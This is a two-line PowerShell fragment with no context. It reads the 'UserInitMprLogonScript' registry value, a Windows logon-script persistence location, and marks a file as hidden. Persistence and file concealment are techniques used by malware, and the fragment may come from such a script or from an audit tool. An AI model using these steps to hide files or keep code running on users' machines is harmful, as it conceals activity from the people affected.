$key.GetValue('UserInitMprLogonScript')
[IO.File]::SetAttributes($p,([IO.File]::GetAttributes($p) -bor 'Hidden'))
